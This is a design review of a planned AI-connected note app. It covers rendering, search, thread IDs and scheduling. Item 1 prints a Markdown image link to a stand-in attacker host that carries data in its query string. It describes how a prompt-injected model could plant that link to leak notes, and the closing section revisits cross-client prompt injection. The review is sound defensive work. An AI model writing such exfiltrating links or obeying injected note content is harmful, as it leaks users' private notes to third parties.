# Minne architecture v1: design review

Review of the "Minne Architecture" sketch (Ideas project, November 2026, v1 after review feedback).
The v1 changes from v0 resolve most of the first review: raw HTML and Excalidraw are gone, threads
are built from writes, notes are patched instead of overwritten, search is hybrid from day one, OAuth
runs in-house with dynamic client registration, and there is a go/no-go check after week 2.

What follows is what still looks weak in v1, ordered by how much it matters.

## Serious

### 1. Remote images in Markdown can leak notes

Plain Markdown still allows `![](https://evil.example/?d=...)`. If an injected instruction gets a
model to write such an image into a note, anyone viewing it (web app or the later MCP Apps view)
sends data to that host. With raw HTML gone, this is the main remaining exfiltration path.

Fix: render images only from Minne's own file store, or route all external images through a
proxy. Show external links as plain text with the full URL visible.

### 2. Phone editing is not designed

The overview says "an edit from your phone follows the same rules", but the web app is only
described as a renderer with a timeline and search. Even ticking a checklist box is a write: it
needs a patch, a version bump and validation. An editor that keeps fenced YAML blocks intact while
you type is a project of its own.

Fix: decide now. Either the web app is read-only in v1 (probably the right call), or define the
small set of edits it allows, such as ticking boxes and appending a paragraph, and nothing else.

### 3. The embedding model is not chosen

Hybrid search is in week 1, but the stack table names no embedding provider. That choice decides:

- Privacy: whether note text leaves the server at all, which matters for a self-hosted tool.
- Cost and latency: every `patch_note` re-embeds the blocks it changed.
- Lock-in: the vector dimension fixes the `chunk` table schema.

Fix: pick one now (a small local model, or a hosted API with the trade-off written down), and run
embedding in a background job rather than inside the write request.

## Worth fixing

### 4. Nested fences break `columns`

"count, then nested blocks" means fences inside a fence. Models get backtick counts wrong
constantly, and remark will treat the inner blocks as text. Options:

- Drop `columns` from v1; `cards` covers most of the need.
- Have `columns` reference other blocks by ID instead of nesting them.
- Use directive syntax (`:::columns`), which nests properly but renders as raw text in the
  Obsidian mirror.

### 5. The page contradicts itself on component syntax

The components table lists callout props as `tone, title, body`, but the example writes
`` ```callout id=c1 tone=warning `` with the body as plain text, not YAML. Pick one rule, for
example: the info string holds only `id`; everything else is YAML in the body. Inconsistent
examples train models to be inconsistent.

### 6. `decision.chosen` matches on label text

If an option is renamed or reworded, nothing is marked chosen. Use an option `id` or an index.

### 7. Thread IDs are missing from some tools

Only `create_note` lists the `thread` argument, yet `thread_note.action` includes `patched` and
`read`. Add `thread` to `patch_note` and `read_note` too, or threads will only ever contain newly
created notes. For the merge fallback (same client, short time window), `Mcp-Session-Id` is a useful
extra hint even though it is not a stable conversation ID.

### 8. Mermaid works against "notes that look good"

Models often write invalid Mermaid. Validating on write means running Mermaid's parser in Node,
which is fiddly for some diagram types, and Mermaid output looks rough next to a polished shadcn
theme. Plan for server-side validation or at least a clear fallback when a diagram fails to render.
Consider limiting v1 to flowcharts and sequence diagrams.

### 9. Week 1 is crowded

OAuth server with DCR, patch operations with block IDs, hybrid search, a renderer and two clients.
Shortcut: Claude Code can connect to an HTTP MCP server with a static `Authorization` header, so
daily use can start on day 1 while OAuth is built for the Claude connector.

## Small

- Only components and headings get IDs, so editing an ordinary paragraph relies on find-and-replace
  or replacing its section. Fine, but say so in the component guide so models do not attempt a
  block-ID patch on a paragraph.
- In the Obsidian mirror, components show up as YAML code blocks. Readable, but worth a line in the
  mirror's README.
- Tenancy (single-user vs multi-tenant) is listed under "maybe later"; it still shapes the auth and
  `space` design, so write down the single-user assumption explicitly.

## Carried over from the v0 review, still open

- Prompt injection between clients (listed as high in the page's own risks). Wrap note content in
  tool results as data written by others, take provenance from the OAuth client ID, and consider
  read-only scopes for some clients.
- Models forgetting to pass the thread ID. Measure it in week 2; the time-window merge is the
  fallback.

## Suggested next edits to the page

1. Add image/link handling (item 1) and phone editing (item 2) to "Open risks".
2. Fix the callout example so it matches the components table (item 5).
3. Add `thread` to `patch_note` and `read_note` in the tools table (item 7).
4. Name the embedding model in "Stack choices" (item 3).
